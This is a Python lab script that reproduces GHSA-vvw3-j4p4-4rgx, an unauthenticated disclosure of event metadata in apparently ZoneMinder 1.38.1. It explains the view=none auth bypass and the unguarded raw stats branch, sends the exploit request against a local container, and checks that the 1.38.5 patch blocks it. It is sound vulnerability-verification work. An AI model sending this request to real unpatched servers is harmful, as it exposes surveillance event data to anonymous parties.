#!/usr/bin/env python3
"""GHSA-vvw3-j4p4-4rgx -- unauthenticated event-metadata disclosure through
`view=none`. No CVE was assigned for this one; the GHSA identifier is the only
one that exists, so it is what the file is named after.

Two vendor defects line up:

  1. `web/index.php:246` (1.38.1) exempts `view=none` from the mandatory-auth
     branch:

         if ( ZM_OPT_USE_AUTH and (!isset($user)) and ($view != 'login')
              and ($view != 'none') )

     That same branch is what answers 401 for AJAX requests, so exempting
     `view=none` also exempts every `view=none&request=...`.

  2. `web/ajax/stats.php`'s `raw` branch has no `canView()` of its own -- its
     non-raw sibling `getStatsTableHTML()` does. It returns whole Events rows
     joined with Monitors:

         Name, Cause, Notes, StartDateTime, DiskSpace, MonitorName, ...

1.38.5 adds one line to `web/ajax/stats.php` and tightens the gate:

    if (!canView('Events')) ajaxError('Insufficient permissions');

    # index.php
    if ( ZM_OPT_USE_AUTH and (!isset($user) or !($user instanceof ZM\\User))
         and ($request or (($view != 'login') and ($view != 'none'))) )

Two rows, one run:

  control   view=console (no session)      challenged on BOTH
  exploit   view=none&request=stats&raw=1  full row on 1.38.1, rejected on 1.38.5

The assertion is on the *content*: a specific marker string the lab seeded into
the event must come back to an anonymous client. "HTTP 200 with some JSON" is not
the finding.

A `raw: []` response means the request reached the sink but `eid`/`fid` matched no
Stats row. That is a different outcome from "not vulnerable", so this script
reports it as `reached-empty` and fails the row rather than calling it a pass or
a plain failure.

Exit 0 only when every row matches --expect.
"""

from __future__ import annotations

import argparse
import json
import sys

import labkit

CVE = "GHSA-vvw3-j4p4-4rgx"
# Seeded into Monitor 1 / Event 1 by the lab image; see docker/rootfs init.
SEEDED_MARKER = "seed event"


def stats(base, opener=None, eid="1", fid="1"):
    return labkit.request(base, "GET", "/index.php",
                          params={"view": "none", "request": "stats",
                                  "eid": eid, "fid": fid, "raw": "1"},
                          opener=opener)


def main():
    ap = argparse.ArgumentParser()
    labkit.common_args(ap, CVE)
    ap.add_argument("--eid", default="1")
    ap.add_argument("--fid", default="1")
    args = ap.parse_args()

    try:
        run, container = labkit.boot(args, CVE)
    except labkit.LabError as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        return 1

    print(f"  {'request':<44}{'observed':<26}{'expected':<26}verdict")
    print("  " + "-" * 100)

    # ---------------------------------------------------------------- control
    r = labkit.request(run.base, "GET", "/index.php", params={"view": "console"})
    challenged = r.status_code in (301, 302, 401) or 'name="password"' in r.text
    run.add("control   view=console (no session)", challenged,
            f"challenged ({r.status_code})" if challenged else f"open ({r.status_code})",
            "challenged", status=r.status_code)

    if not challenged:
        print(f"\nERROR: view=console answered an anonymous client "
              f"(HTTP {r.status_code}); the console is open, so a row returned by "
              f"the stats request would not be a finding.", file=sys.stderr)
        labkit.cleanup(run, container, args, 1)
        return 1

    # ---------------------------------------------------------------- exploit
    r = stats(run.base, eid=args.eid, fid=args.fid)
    rows = None
    if r.status_code == 200:
        try:
            rows = json.loads(r.text).get("raw")
        except (ValueError, AttributeError):
            rows = None

    if r.status_code == 200 and isinstance(rows, list) and rows:
        if SEEDED_MARKER in r.text:
            seen = f"row disclosed ({len(r.text)}B)"
        else:
            seen = "row disclosed, marker absent"
    elif r.status_code == 200 and isinstance(rows, list) and not rows:
        # Reached the unguarded sink, but this eid/fid has no Stats row.
        seen = "reached-empty"
    elif r.status_code in (301, 302, 401):
        seen = f"challenged ({r.status_code})"
    else:
        seen = f"other({r.status_code})"

    if args.expect == "1.38.1":
        expected, ok_row = "row disclosed", seen.startswith("row disclosed") and \
            SEEDED_MARKER in r.text
        headline = ("an anonymous client received a full Events row, including the "
                    "seeded marker, from view=none&request=stats&raw=1")
    else:
        expected, ok_row = "challenged", seen.startswith("challenged")
        headline = ("view=none no longer bypasses the AJAX auth branch: the same "
                    "anonymous request is challenged")

    run.add("exploit   view=none&request=stats&raw=1", ok_row, seen, expected,
            status=r.status_code, body=r.text[:400])

    if seen == "reached-empty":
        print("\nNOTE: the sink was reached but eid/fid matched no Stats row "
              "(`raw: []`). That is not the same as 'not vulnerable' -- check the "
              "fixture ids with --eid/--fid.")

    code = run.finish(ok_row, headline, args.json)
    labkit.cleanup(run, container, args, code)
    return code


if __name__ == "__main__":
    sys.exit(main())
